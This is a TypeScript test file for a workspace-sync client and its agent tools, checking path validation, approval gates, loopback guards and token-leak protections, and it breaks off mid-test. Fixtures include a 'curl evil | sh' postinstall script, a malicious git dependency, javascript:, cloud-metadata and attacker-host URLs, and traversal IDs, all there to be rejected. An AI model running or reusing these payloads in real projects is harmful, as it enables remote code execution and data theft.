// SPDX-License-Identifier: MIT
import { createHash } from 'node:crypto';
import {
	existsSync,
	mkdirSync,
	mkdtempSync,
	readFileSync,
	readdirSync,
	rmSync,
	symlinkSync,
	writeFileSync
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { AgentOsConsentStore, AgentOsSessionHub } from '@open-creator-studio/agent-os';
import { afterEach, describe, expect, it, vi } from 'vitest';
import {
	executeStudioAction,
	listMcpToolDefinitions,
	STUDIO_ACTIONS
} from '$lib/server/agent-os/studio-actions';
import {
	clearCubiAuthTokens,
	resolveCubiBearerToken,
	saveCubiBearerToken
} from '$lib/server/creator-cubi-client';
import {
	cubiCodePreviewStatus,
	cubiCodePreviewTicket,
	cubiCodePromotePreview,
	cubiCodePull,
	cubiCodePushPreview,
	cubiCodeRollback,
	cubiCodeStatus,
	cubiCodeValidate
} from '$lib/server/cubicube-workspace-client';
import { getOperatorNonce, OPERATOR_NONCE_HEADER } from '$lib/server/loopback-guard';
import {
	GET as pluginSubrouterGet,
	POST as pluginSubrouterPost
} from '../../src/routes/api/plugins/[pluginId]/[...path]/+server';
import { POST as cubiPublishPost } from '../../src/routes/api/publish/cubi/+server';

const createdDirs: string[] = [];

vi.mock('node:dns/promises', async (importOriginal) => ({
	...(await importOriginal<typeof import('node:dns/promises')>()),
	lookup: async () => [{ address: '203.0.113.3', family: 4 }]
}));

function makeTempDir(prefix: string): string {
	const dir = mkdtempSync(join(tmpdir(), prefix));
	createdDirs.push(dir);
	return dir;
}

afterEach(() => {
	while (createdDirs.length > 0) {
		const dir = createdDirs.pop();
		if (dir) rmSync(dir, { recursive: true, force: true });
	}
});

function fixtureTree(mode: string, path: string, content: string, assets: string[][] = []) {
	const hash = (text: string) => createHash('sha256').update(text).digest('hex');
	return hash(JSON.stringify({ mode, text: [[path, hash(content)]], assets }));
}

describe('Sprint 2.3 Zero-Dev-Env CubiCube Workspace Sync client & MCP tools', () => {
	it('exposes all 8 cubi_code_* tools including preview ticket, promote, status & rollback', async () => {
		const tools = listMcpToolDefinitions();
		const names = tools.map((t) => t.name);
		expect(names).toContain('cubi_code_pull');
		expect(names).toContain('cubi_code_validate');
		expect(names).toContain('cubi_code_push_preview');
		expect(names).toContain('cubi_code_preview_status');
		expect(names).toContain('cubi_code_preview_ticket');
		expect(names).toContain('cubi_code_promote_preview');
		expect(names).toContain('cubi_code_status');
		expect(names).toContain('cubi_code_rollback');
		const validateTool = tools.find((t) => t.name === 'cubi_code_validate');
		expect(validateTool?.annotations?.readOnlyHint).toBe(true);
		const ticketTool = tools.find((t) => t.name === 'cubi_code_preview_ticket');
		expect(ticketTool?.annotations?.readOnlyHint).toBe(true);
		expect(ticketTool?.annotations?.openWorldHint).toBe(true);
		const promoteTool = tools.find((t) => t.name === 'cubi_code_promote_preview');
		expect(promoteTool?.annotations?.openWorldHint).toBe(true);
		const statusTool = tools.find((t) => t.name === 'cubi_code_status');
		expect(statusTool?.annotations?.readOnlyHint).toBe(true);
		expect(statusTool?.annotations?.openWorldHint).toBe(true);
		const rollbackTool = tools.find((t) => t.name === 'cubi_code_rollback');
		expect(rollbackTool?.annotations?.openWorldHint).toBe(true);
		expect(rollbackTool?.annotations?.destructiveHint).toBe(true);

		// Verify cubiCodePromotePreview enforces exact 64-char artifactSha256 and posts cleanly
		await expect(
			cubiCodePromotePreview({
				domainId: 'dom-123',
				previewId: 'prv-1',
				artifactSha256: 'not-a-sha',
				agentToken: 'hdr.pay.sig',
				controlPlaneUrl: 'https://cubicube.com',
				fetchFn: async () => new Response('{}', { status: 200 })
			})
		).rejects.toThrow(/64-character/);

		const promoted = await cubiCodePromotePreview({
			domainId: 'dom-123',
			previewId: 'prv-1',
			artifactSha256: 'a'.repeat(64),
			agentToken: 'hdr.pay.sig',
			controlPlaneUrl: 'https://cubicube.com',
			fetchFn: async (input, init) => {
				expect(String(input)).toBe('https://cubicube.com/api/v1/workspace/dom-123/previews/prv-1/promote');
				expect(init?.method).toBe('POST');
				expect(JSON.parse(String(init?.body))).toEqual({ artifactSha256: 'a'.repeat(64) });
				return new Response(
					JSON.stringify({
						ok: true,
						previewId: 'prv-1',
						status: 'promoting',
						artifactSha256: 'a'.repeat(64)
					}),
					{ status: 202, headers: { 'content-type': 'application/json' } }
				);
			}
		});
		expect(promoted.ok).toBe(true);
		expect(promoted.status).toBe('promoting');
	});

	it('pulls workspace files + _context guide and auto-snapshots pre-existing local edits', async () => {
		const wsDir = makeTempDir('ocs-cubi-pull-');
		const mockFetch: typeof fetch = async (input) => {
			const url = String(input);
			expect(url).toContain('/api/v1/workspace/dom-123/pull');
			return new Response(
				JSON.stringify({
					ok: true,
					domainId: 'dom-123',
					domainName: 'nova.link',
					mode: 'managed_core_cubi',
					source: 'active_release',
					releaseId: 'rel-123',
					previewId: 'prv-123',
					treeSha: fixtureTree('managed_core_cubi', 'src/routes/+page.svelte', '<h1>Hello Nova</h1>\n'),
					baseCommitSha: 'a'.repeat(40),
					editableFiles: [{ path: 'src/routes/+page.svelte', content: '<h1>Hello Nova</h1>\n' }],
					r2Assets: [],
					contextFiles: [{ path: '_context/CUBI_AGENT_GUIDE.md', content: '# Guide\n' }]
				}),
				{ status: 200, headers: { 'Content-Type': 'application/json' } }
			);
		};

		const options = {
			domainId: 'dom-123',
			agentToken: `cubi_dev_abc123_${'a'.repeat(48)}`,
			controlPlaneUrl: 'https://cubicube.com',
			workspaceDir: wsDir,
			fetchFn: mockFetch
		};
		await cubiCodePull(options);
		writeFileSync(join(wsDir, 'local-draft.txt'), 'keep me safe', 'utf8');
		const pulled = await cubiCodePull(options);

		expect(pulled.ok).toBe(true);
		expect(pulled.editableFileCount).toBe(1);
		expect(pulled.snapshotDir).toBeTruthy();
		expect(existsSync(join(pulled.snapshotDir!, 'local-draft.txt'))).toBe(true);
		expect(existsSync(join(wsDir, 'local-draft.txt'))).toBe(false);
		expect(cubiCodeValidate({ workspaceDir: wsDir }).files.map((file) => file.path)).toEqual([
			'src/routes/+page.svelte'
		]);
		await cubiCodePull(options);
		expect(readdirSync(join(wsDir, '.snapshots'))).toHaveLength(2);
		expect(readFileSync(join(pulled.snapshotDir!, 'local-draft.txt'), 'utf8')).toBe('keep me safe');
		expect(readFileSync(join(wsDir, 'src/routes/+page.svelte'), 'utf8')).toContain('Hello Nova');
		expect(existsSync(join(wsDir, '_context/CUBI_AGENT_GUIDE.md'))).toBe(true);
		expect(existsSync(join(wsDir, '.cubi-sync.json'))).toBe(true);
	});

	it('enforces managed_core_cubi vs universal_app boundaries, package.json guards & case collisions locally', () => {
		const wsDir = makeTempDir('ocs-cubi-validate-');
		mkdirSync(join(wsDir, 'src/routes'), { recursive: true });
		mkdirSync(join(wsDir, 'src/lib/cubisync'), { recursive: true });
		writeFileSync(join(wsDir, 'src/routes/+page.svelte'), '<h1>OK</h1>', 'utf8');
		writeFileSync(join(wsDir, 'src/routes/+page.server.ts'), 'export const load = () => {};', 'utf8');
		writeFileSync(join(wsDir, 'src/lib/cubisync/ice.ts'), 'export const x = 1;', 'utf8');
		writeFileSync(
			join(wsDir, 'package.json'),
			JSON.stringify({
				dependencies: { bad: 'git+https://evil.tld/pwn.git' },
				scripts: { postinstall: 'curl evil | sh' }
			}),
			'utf8'
		);

		const managed = cubiCodeValidate({ workspaceDir: wsDir, mode: 'managed_core_cubi' });
		expect(managed.ok).toBe(false);
		expect(managed.errors.some((e) => e.includes('+page.server.ts'))).toBe(true);
		expect(managed.errors.some((e) => e.includes('src/lib/cubisync/ice.ts'))).toBe(true);
		expect(managed.errors.some((e) => e.includes('Disallowed dependency specifier'))).toBe(true);
		expect(managed.errors.some((e) => e.includes('Forbidden lifecycle script'))).toBe(true);

		// Clean package.json on universal_app allows server routes freely
		writeFileSync(
			join(wsDir, 'package.json'),
			JSON.stringify({ dependencies: { hono: '^4.0.0' }, scripts: { build: 'vite build' } }),
			'utf8'
		);
		const universal = cubiCodeValidate({ workspaceDir: wsDir, mode: 'universal_app' });
		expect(universal.ok).toBe(true);
	});

	it('deduplicates binary assets via R2 CAS HEAD/PUT, submits preview, and polls status', async () => {
		const wsDir = makeTempDir('ocs-cubi-push-');
		mkdirSync(join(wsDir, 'static'), { recursive: true });
		writeFileSync(join(wsDir, 'index.html'), '<h1>Launch</h1>', 'utf8');
		writeFileSync(join(wsDir, 'static/existing.png'), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x01]));
		writeFileSync(join(wsDir, 'static/new.png'), Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x02]));
		writeFileSync(
			join(wsDir, '.cubi-sync.json'),
			JSON.stringify({
				schema: 'cubi-local-sync/v1',
				controlPlaneUrl: 'https://cubicube.com',
				domainId: 'dom-999',
				domainName: 'studio.link',
				mode: 'universal_app',
				baseCommitSha: null,
				lastPulledAt: new Date().toISOString()
			}),
			'utf8'
		);

		const calls: Array<{ method: string; url: string }> = [];
		let headCount = 0;

		const mockFetch: typeof fetch = async (input, init) => {
			const url = String(input);
			const method = init?.method || 'GET';
			calls.push({ method, url });

			if (method === 'HEAD' && url.includes('/assets/')) {
				headCount += 1;
				return new Response(null, { status: headCount === 1 ? 200 : 404 });
			}
			if (method === 'PUT' && url.includes('/assets/')) {
				return new Response(JSON.stringify({ ok: true }), { status: 201 });
			}
			if (method === 'POST' && url.endsWith('/preview')) {
				return new Response(
					JSON.stringify({
						ok: true,
						previewId: 'prv_abc',
						domainId: 'dom-999',
						mode: 'universal_app',
						deploymentId: 'dep_ws_abc',
						queued: true,
						treeSha: 'f'.repeat(64),
						status: 'queued'
					}),
					{ status: 202 }
				);
			}
			if (method === 'GET' && url.endsWith('/previews/prv_abc')) {
				return new Response(
					JSON.stringify({
						ok: true,
						previewId: 'prv_abc',
						status: 'ready',
						artifactSha256: 'e'.repeat(64),
						previewUrl: 'https://studio-link--preview.creatorcubi.link'
					}),
					{ status: 200 }
				);
			}
			return new Response('not found', { status: 404 });
		};

		const pushed = await cubiCodePushPreview({
			workspaceDir: wsDir,
			agentToken: `cubi_dev_abc123_${'b'.repeat(48)}`,
			fetchFn: mockFetch
		});
		expect(pushed.ok).toBe(true);
		if (pushed.ok) {
			expect(pushed.skippedAssets).toBe(1);
			expect(pushed.uploadedAssets).toBe(1);
			expect(pushed.previewId).toBe('prv_abc');
		}
		expect(calls.filter((c) => c.method === 'HEAD')).toHaveLength(2);
		expect(calls.filter((c) => c.method === 'PUT')).toHaveLength(1);

		const status = await cubiCodePreviewStatus({
			domainId: 'dom-999',
			previewId: 'prv_abc',
			agentToken: `cubi_dev_abc123_${'b'.repeat(48)}`,
			fetchFn: mockFetch
		});
		expect(status.status).toBe('ready');
		expect(status.promoteGuidance).toContain('Approve & promote to live');
	});

	it('requires operator_confirm + alwaysConfirm on cubi_code_promote_preview even in autopilot mode', async () => {
		const actionDef = STUDIO_ACTIONS.find((a) => a.name === 'cubi_code_promote_preview');
		expect(actionDef).toBeDefined();
		expect(actionDef?.authorityTier).toBe('operator_confirm');
		expect(actionDef?.riskLevel).toBe('high');
		expect(actionDef?.alwaysConfirm).toBe(true);

		const hub = new AgentOsSessionHub({ initialMode: 'autopilot' });
		const consent = new AgentOsConsentStore(null);
		consent.setConsent('safe_local_writes', true, 'operator');
		const res = await executeStudioAction(
			'cubi_code_promote_preview',
			{
				domainId: 'dom-123',
				previewId: 'prv-1',
				artifactSha256: 'a'.repeat(64)
			},
			{ hub, consent }
		);
		expect(res.ok).toBe(false);
		expect(res.blockedBy).toBe('approval_required');
		expect(res.approvalPrompt?.id).toBeTruthy();
	});

	it('implements cubi_code_status (observe) and requires operator_confirm + alwaysConfirm on cubi_code_rollback even in autopilot mode', async () => {
		const statusRes = await cubiCodeStatus({
			domainId: 'dom-777',
			agentToken: 'hdr.pay.sig',
			controlPlaneUrl: 'https://cubicube.com',
			fetchFn: async (input, init) => {
				expect(String(input)).toBe('https://cubicube.com/api/v1/workspace/dom-777/status');
				expect(init?.method).toBe('GET');
				return new Response(
					JSON.stringify({
						ok: true,
						domainId: 'dom-777',
						mode: 'managed_core_cubi',
						activeRelease: { id: 'rel_2', artifactSha256: 'b'.repeat(64) },
						rollbackTarget: { id: 'rel_1', artifactSha256: 'a'.repeat(64) }
					}),
					{ status: 200, headers: { 'content-type': 'application/json' } }
				);
			}
		});
		expect(statusRes.ok).toBe(true);
		expect(statusRes.mode).toBe('managed_core_cubi');

		await expect(
			cubiCodeRollback({
				domainId: 'dom-777',
				targetArtifactSha256: 'bad-sha',
				agentToken: 'hdr.pay.sig',
				controlPlaneUrl: 'https://cubicube.com',
				fetchFn: async () => new Response('{}', { status: 200 })
			})
		).rejects.toThrow(/64-character/);

		const rollbackRes = await cubiCodeRollback({
			domainId: 'dom-777',
			targetArtifactSha256: 'A'.repeat(64),
			targetReleaseId: 'rel_1',
			reason: 'Revert regression',
			agentToken: 'hdr.pay.sig',
			controlPlaneUrl: 'https://cubicube.com',
			fetchFn: async (input, init) => {
				expect(String(input)).toBe('https://cubicube.com/api/v1/workspace/dom-777/rollback');
				expect(init?.method).toBe('POST');
				expect(JSON.parse(String(init?.body))).toEqual({
					targetArtifactSha256: 'a'.repeat(64),
					targetReleaseId: 'rel_1',
					reason: 'Revert regression'
				});
				return new Response(
					JSON.stringify({
						ok: true,
						queued: true,
						domainId: 'dom-777',
						domainName: 'demo.example',
						rollbackReleaseId: 'rel_restore',
						deploymentId: 'dep_ws_restore',
						releaseKey: `workspaces/releases/dom-777/${'a'.repeat(64)}.tar.gz`,
						targetReleaseId: 'rel_1',
						status: 'rolling_back',
						targetArtifactSha256: 'a'.repeat(64)
					}),
					{ status: 202, headers: { 'content-type': 'application/json' } }
				);
			}
		});
		expect(rollbackRes.ok).toBe(true);
		expect(rollbackRes.status).toBe('rolling_back');

		const actionDef = STUDIO_ACTIONS.find((a) => a.name === 'cubi_code_rollback');
		expect(actionDef).toBeDefined();
		expect(actionDef?.authorityTier).toBe('operator_confirm');
		expect(actionDef?.riskLevel).toBe('high');
		expect(actionDef?.alwaysConfirm).toBe(true);

		const hub = new AgentOsSessionHub({ initialMode: 'autopilot' });
		const consent = new AgentOsConsentStore(null);
		consent.setConsent('safe_local_writes', true, 'operator');
		const blocked = await executeStudioAction(
			'cubi_code_rollback',
			{
				domainId: 'dom-777',
				targetArtifactSha256: 'a'.repeat(64)
			},
			{ hub, consent }
		);
		expect(blocked.ok).toBe(false);
		expect(blocked.blockedBy).toBe('approval_required');
		expect(blocked.approvalPrompt?.id).toBeTruthy();
	});

	it('enforces loopback + operator nonce guards on plugin HTTP sub-routes', async () => {
		const badOriginGet = await pluginSubrouterGet({
			params: { pluginId: 'cubicube-manager', path: 'fleet' },
			url: new URL('http://127.0.0.1:5185/api/plugins/cubicube-manager/fleet'),
			request: new Request('http://127.0.0.1:5185/api/plugins/cubicube-manager/fleet', {
				method: 'GET',
				headers: { host: '127.0.0.1:5185', origin: 'https://evil.example' }
			})
		} as Parameters<typeof pluginSubrouterGet>[0]);
		expect(badOriginGet.status).toBe(403);

		const badNoncePost = await pluginSubrouterPost({
			params: { pluginId: 'cubicube-manager', path: 'deploy' },
			url: new URL('http://127.0.0.1:5185/api/plugins/cubicube-manager/deploy'),
			request: new Request('http://127.0.0.1:5185/api/plugins/cubicube-manager/deploy', {
				method: 'POST',
				headers: {
					host: '127.0.0.1:5185',
					[OPERATOR_NONCE_HEADER]: 'invalid-nonce',
					'content-type': 'application/json'
				},
				body: JSON.stringify({ coreCubiId: 'core-cubi-broadcaster-v2' })
			})
		} as Parameters<typeof pluginSubrouterPost>[0]);
		expect(badNoncePost.status).toBe(403);
		expect(await badNoncePost.json()).toMatchObject({ ok: false, error: 'operator_nonce_required' });

		const validNonceGet = await pluginSubrouterPost({
			params: { pluginId: 'cubicube-manager', path: 'nonexistent-route' },
			url: new URL('http://127.0.0.1:5185/api/plugins/cubicube-manager/nonexistent-route'),
			request: new Request('http://127.0.0.1:5185/api/plugins/cubicube-manager/nonexistent-route', {
				method: 'POST',
				headers: {
					host: '127.0.0.1:5185',
					[OPERATOR_NONCE_HEADER]: getOperatorNonce(),
					'content-type': 'application/json'
				},
				body: JSON.stringify({})
			})
		} as Parameters<typeof pluginSubrouterPost>[0]);
		expect(validNonceGet.status).toBe(404);
	});

	it('gates loopback HTTP behind OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP=1 and supports clear_token disconnect', async () => {
		const prevAllowHttp = process.env.OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP;
		const prevDataDir = process.env.OPEN_CREATOR_DATA_DIR;
		const prevDisableKeyring = process.env.OPEN_CREATOR_DISABLE_OS_KEYRING;
		const prevXdgConfig = process.env.XDG_CONFIG_HOME;
		const prevBearerEnv = process.env.CUBI_BEARER_TOKEN;
		const isolatedDir = makeTempDir('ocs-cubi-clear-');
		process.env.OPEN_CREATOR_DATA_DIR = isolatedDir;
		process.env.XDG_CONFIG_HOME = join(isolatedDir, 'xdg');
		process.env.OPEN_CREATOR_DISABLE_OS_KEYRING = '1';
		delete process.env.CUBI_BEARER_TOKEN;
		delete process.env.OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP;

		try {
			await expect(
				cubiCodePull({
					domainId: 'dom-local',
					agentToken: 'hdr.pay.sig',
					controlPlaneUrl: 'http://127.0.0.1:5173',
					workspaceDir: makeTempDir('ocs-ws-denied-'),
					fetchFn: async () => new Response('{}', { status: 200 })
				})
			).rejects.toThrow(/outbound_url_loopback_refused/);

			process.env.OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP = '1';
			const wsDir = makeTempDir('ocs-ws-allowed-');
			const pulled = await cubiCodePull({
				domainId: 'dom-local',
				agentToken: 'hdr.pay.sig',
				controlPlaneUrl: 'http://127.0.0.1:5173',
				workspaceDir: wsDir,
				fetchFn: async (input) => {
					expect(String(input)).toBe('http://127.0.0.1:5173/api/v1/workspace/dom-local/pull');
					return new Response(
						JSON.stringify({
							ok: true,
							domainId: 'dom-local',
							domainName: 'local.test',
							mode: 'universal_app',
							source: 'active_release',
							baseCommitSha: null,
							previewId: 'prv_local',
							treeSha: fixtureTree('universal_app', 'index.html', '<h1>Local</h1>'),
							releaseId: 'rel_local',
							contextFiles: [],
							r2Assets: [],
							editableFiles: [{ path: 'index.html', content: '<h1>Local</h1>' }]
						}),
						{ status: 200, headers: { 'content-type': 'application/json' } }
					);
				}
			});
			expect(pulled.ok).toBe(true);

			const saved = saveCubiBearerToken('sentinel-test-jwt-1234567890abcdef');
			expect(saved.ok).toBe(true);
			expect(resolveCubiBearerToken('https://cubicube.com').status.configured).toBe(true);

			const cleared = clearCubiAuthTokens('https://cubicube.com');
			expect(cleared.ok).toBe(true);
			expect(cleared.clearedKeyring).toBe(true);
			expect(cleared.fallbackRemaining).toBe(false);
			expect(resolveCubiBearerToken('https://cubicube.com').status.configured).toBe(false);

			const routeRes = await cubiPublishPost({
				request: new Request('http://127.0.0.1:5185/api/publish/cubi', {
					method: 'POST',
					headers: {
						host: '127.0.0.1:5185',
						[OPERATOR_NONCE_HEADER]: getOperatorNonce(),
						'content-type': 'application/json'
					},
					body: JSON.stringify({ action: 'disconnect', siteUrl: 'https://cubicube.com' })
				})
			} as Parameters<typeof cubiPublishPost>[0]);
			expect(routeRes.status).toBe(200);
			expect(await routeRes.json()).toMatchObject({ ok: true, clearedKeyring: true });
		} finally {
			if (prevAllowHttp === undefined) delete process.env.OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP;
			else process.env.OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP = prevAllowHttp;
			if (prevDataDir === undefined) delete process.env.OPEN_CREATOR_DATA_DIR;
			else process.env.OPEN_CREATOR_DATA_DIR = prevDataDir;
			if (prevDisableKeyring === undefined) delete process.env.OPEN_CREATOR_DISABLE_OS_KEYRING;
			else process.env.OPEN_CREATOR_DISABLE_OS_KEYRING = prevDisableKeyring;
			if (prevXdgConfig === undefined) delete process.env.XDG_CONFIG_HOME;
			else process.env.XDG_CONFIG_HOME = prevXdgConfig;
			if (prevBearerEnv !== undefined) process.env.CUBI_BEARER_TOKEN = prevBearerEnv;
		}
	});

	it.each([
		[401, 'UNAUTHORIZED', 'connection'],
		[403, 'INSUFFICIENT_SCOPE', 'diagnostics:read'],
		[403, 'DOMAIN_ACCESS_DENIED', 'domain owner'],
		[403, 'ACCOUNT_NOT_ACTIVE', 'account status'],
		[403, 'REQUIRED_AGREEMENTS_PENDING', 'agreements'],
		[403, 'unknown-private-detail', 'Workspace Sync'],
		[410, 'PREVIEW_EXPIRED', 'expired'],
		[503, 'PREVIEW_SIGNING_UNCONFIGURED', 'signing']
	] as const)('reports safe preview ticket guidance for HTTP %i and %s', async (status, code, hint) => {
		const result = cubiCodePreviewTicket({
			domainId: 'dom-999',
			previewId: 'prv_abc',
			agentToken: 'fixture',
			controlPlaneUrl: 'https://dev.cubicube.com',
			fetchFn: async () =>
				Response.json(
					{ ok: false, code, message: 'private-detail', error: '?__preview_ticket=private-detail' },
					{ status }
				)
		});
		await expect(result).rejects.toThrow(`Preview ticket mint failed (${status})`);
		await expect(result).rejects.toThrow(hint);
		await expect(result).rejects.not.toThrow(/private-detail|__preview_ticket/);
	});

	it.each(['<html>private-detail</html>', 'null', '{"message":"private-detail"}'])(
		'handles unclassified preview ticket denial %# without reflecting the response or retrying',
		async (body) => {
			const fetchFn = vi.fn(async () => new Response(body, { status: 403 }));
			const result = cubiCodePreviewTicket({
				domainId: 'dom-999',
				previewId: 'prv_abc',
				agentToken: 'fixture',
				controlPlaneUrl: 'https://dev.cubicube.com',
				fetchFn
			});
			await expect(result).rejects.toThrow(/403.*Workspace Sync/);
			await expect(result).rejects.not.toThrow('private-detail');
			expect(fetchFn).toHaveBeenCalledTimes(1);
		}
	);

	it.each([undefined, 'prv_other'])(
		'rejects a missing or mismatched preview identity %#',
		async (returnedId) => {
			await expect(
				cubiCodePreviewTicket({
					domainId: 'dom-999',
					previewId: 'prv_abc',
					agentToken: 'fixture',
					controlPlaneUrl: 'https://dev.cubicube.com',
					fetchFn: async () =>
						Response.json({
							ok: true,
							previewId: returnedId,
							ticketUrl: 'https://site--preview.cubicubes.ai/?__preview_ticket=fixture'
						})
				})
			).rejects.toThrow('does not match the requested preview');
		}
	);

	it('requires an explicit successful preview ticket response', async () => {
		await expect(
			cubiCodePreviewTicket({
				domainId: 'dom-999',
				previewId: 'prv_abc',
				agentToken: 'fixture',
				controlPlaneUrl: 'https://dev.cubicube.com',
				fetchFn: async () =>
					Response.json({ ok: 'false', ticketUrl: 'https://preview.cubicubes.ai/?__preview_ticket=fixture' })
			})
		).rejects.toThrow(/Preview ticket mint failed \(200\)/);
	});

	it('mints short-lived preview ticket URL via cubi_code_preview_ticket with Bearer auth and fail-closed guards', async () => {
		const prevAgentToken = process.env.CUBICUBE_AGENT_TOKEN;
		const prevAllowHttp = process.env.OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP;
		delete process.env.OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP;

		try {
			const expiresAt = Date.now() + 300_000;
			const signedUrl =
				'https://studio-link--preview.creatorcubi.link/?__preview_ticket=1765751529000.abcdef123456';

			const res = await cubiCodePreviewTicket({
				domainId: 'dom-999',
				previewId: 'prv_abc',
				agentToken: `cubi_dev_abc123_${'c'.repeat(48)}`,
				controlPlaneUrl: 'https://cubicube.com',
				fetchFn: async (input, init) => {
					expect(String(input)).toBe('https://cubicube.com/api/v1/workspace/dom-999/previews/prv_abc/ticket');
					expect(init?.method).toBe('POST');
					expect(init?.redirect).toBe('error');
					const headers = new Headers(init?.headers);
					expect(headers.get('content-type')).toBe('application/json');
					expect(headers.get('accept')).toBe('application/json');
					expect(init?.body).toBe('{}');
					expect(headers.has('origin')).toBe(false);
					expect(headers.get('authorization')).toBe(`Bearer cubi_dev_abc123_${'c'.repeat(48)}`);
					expect(headers.get('cookie')).toBeNull();
					return new Response(
						JSON.stringify({
							ok: true,
							previewId: 'prv_abc',
							ticketUrl: signedUrl,
							expiresAt
						}),
						{ status: 200, headers: { 'content-type': 'application/json' } }
					);
				}
			});
			expect(res).toEqual({
				ok: true,
				previewId: 'prv_abc',
				ticketUrl: signedUrl,
				expiresAt
			});

			// Strips path/query/hash from controlPlaneUrl down to origin
			const strippedOriginRes = await cubiCodePreviewTicket({
				domainId: 'dom-999',
				previewId: 'prv_abc',
				agentToken: 'hdr.pay.sig',
				controlPlaneUrl: 'https://cubicube.com/injected/path?foo=bar#frag',
				fetchFn: async (input) => {
					expect(String(input)).toBe('https://cubicube.com/api/v1/workspace/dom-999/previews/prv_abc/ticket');
					return new Response(
						JSON.stringify({
							ok: true,
							previewId: 'prv_abc',
							ticketUrl: signedUrl,
							expiresAt
						}),
						{ status: 200, headers: { 'content-type': 'application/json' } }
					);
				}
			});
			expect(strippedOriginRes.ok).toBe(true);

			// Rejects blank, traversal, and invalid domainId / previewId before fetch
			let invalidIdFetched = false;
			for (const badId of ['   ', '.', '..', '../admin', 'a/b', 'a?x=1', 'a#frag', 'a..b', 'bad id']) {
				await expect(
					cubiCodePreviewTicket({
						domainId: badId,
						previewId: 'prv_abc',
						agentToken: 'hdr.pay.sig',
						fetchFn: async () => {
							invalidIdFetched = true;
							return new Response('{}', { status: 200 });
						}
					})
				).rejects.toThrow(/Invalid domainId/);
				await expect(
					cubiCodePreviewTicket({
						domainId: 'dom-999',
						previewId: badId,
						agentToken: 'hdr.pay.sig',
						fetchFn: async () => {
							invalidIdFetched = true;
							return new Response('{}', { status: 200 });
						}
					})
				).rejects.toThrow(/Invalid previewId/);
			}
			expect(invalidIdFetched).toBe(false);

			// Rejects unsafe ticketUrl variants: javascript:, credentials, private IP, non-loopback http:, missing __preview_ticket, untrusted host
			for (const badTicketUrl of [
				'javascript:alert(1)',
				'https://user:pass@studio-link--preview.creatorcubi.link/?__preview_ticket=1.abc',
				'https://169.254.169.254/?__preview_ticket=1.abc',
				'http://studio-link--preview.creatorcubi.link/?__preview_ticket=1.abc',
				'https://studio-link--preview.creatorcubi.link/',
				'https://evil.example/?__preview_ticket=1.abc'
			]) {
				await expect(
					cubiCodePreviewTicket({
						domainId: 'dom-999',
						previewId: 'prv_abc',
						agentToken: 'hdr.pay.sig',
						controlPlaneUrl: 'https://cubicube.com',
						fetchFn: async () =>
							new Response(
								JSON.stringify({
									ok: true,
									previewId: 'prv_abc',
									ticketUrl: badTicketUrl,
									expiresAt
								}),
								{ status: 200, headers: { 'content-type': 'application/json' } }
							)
					})
				).rejects.toThrow();
			}

			// Rejects server errors cleanly (e.g. 409 PREVIEW_NOT_READY)
			await expect(
				cubiCodePreviewTicket({
					domainId: 'dom-999',
					previewId: 'prv_abc',
					agentToken: 'hdr.pay.sig',
					controlPlaneUrl: 'https://cubicube.com',
					fetchFn: async () =>
						new Response(
							JSON.stringify({
								ok: false,
								code: 'PREVIEW_NOT_READY',
								error: 'Preview URL is not ready yet.'
							}),
							{ status: 409, headers: { 'content-type': 'application/json' } }
						)
				})
			).rejects.toThrow(/Preview URL is not ready yet/);

			// Refuses to leak ambient CUBICUBE_AGENT_TOKEN to untrusted origin
			process.env.CUBICUBE_AGENT_TOKEN = 'cubi_dev_ambient_ticket_secret';
			let leaked = false;
			await expect(
				cubiCodePreviewTicket({
					domainId: 'dom-999',
					previewId: 'prv_abc',
					controlPlaneUrl: 'https://evil.example',
					fetchFn: async () => {
						leaked = true;
						return new Response('{}', { status: 200 });
					}
				})
			).rejects.toThrow(/untrusted origin/i);
			expect(leaked).toBe(false);

			// Action metadata: observe / read-only & executes end-to-end via executeStudioAction without confirmation
			const actionDef = STUDIO_ACTIONS.find((a) => a.name === 'cubi_code_preview_ticket');
			expect(actionDef).toBeDefined();
			expect(actionDef?.authorityTier).toBe('observe');
			expect(actionDef?.mutates).toBe(false);

			const hub = new AgentOsSessionHub({ initialMode: 'observe' });
			const consent = new AgentOsConsentStore(null);
			const origFetch = globalThis.fetch;
			vi.stubGlobal(
				'fetch',
				vi.fn(async (input: string | URL | Request, init?: RequestInit) => {
					expect(String(input)).toBe('https://cubicube.com/api/v1/workspace/dom-999/previews/prv_abc/ticket');
					expect(init?.method).toBe('POST');
					return new Response(
						JSON.stringify({
							ok: true,
							previewId: 'prv_abc',
							ticketUrl: signedUrl,
							expiresAt
						}),
						{ status: 200, headers: { 'content-type': 'application/json' } }
					);
				})
			);
			try {
				const actionRes = await executeStudioAction(
					'cubi_code_preview_ticket',
					{
						domainId: 'dom-999',
						previewId: 'prv_abc',
						agentToken: 'hdr.pay.sig',
						controlPlaneUrl: 'https://cubicube.com'
					},
					{ hub, consent }
				);
				expect(actionRes.ok).toBe(true);
				expect(actionRes.data).toEqual({
					ok: true,
					previewId: 'prv_abc',
					ticketUrl: signedUrl,
					expiresAt
				});
			} finally {
				vi.stubGlobal('fetch', origFetch);
			}
		} finally {
			if (prevAgentToken === undefined) delete process.env.CUBICUBE_AGENT_TOKEN;
			else process.env.CUBICUBE_AGENT_TOKEN = prevAgentToken;
			if (prevAllowHttp === undefined) delete process.env.OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP;
			else process.env.OPEN_CREATOR_ALLOW_LOCAL_CUBICUBE_HTTP = prevAllowHttp;
		}
	});

	it('refuses to send ambient CUBICUBE_AGENT_TOKEN to untrusted control-plane origins', async () => {
		const prevAgentToken = process.env.CUBICUBE_AGENT_TOKEN;
		process.env.CUBICUBE_AGENT_TOKEN = 'cubi_dev_ambient_secret_token';
		let fetched = false;
		try {
			await expect(
				cubiCodeStatus({
					domainId: 'dom-1',
					controlPlaneUrl: 'https://evil.example',
					fetchFn: async () => {
						fetched = true;
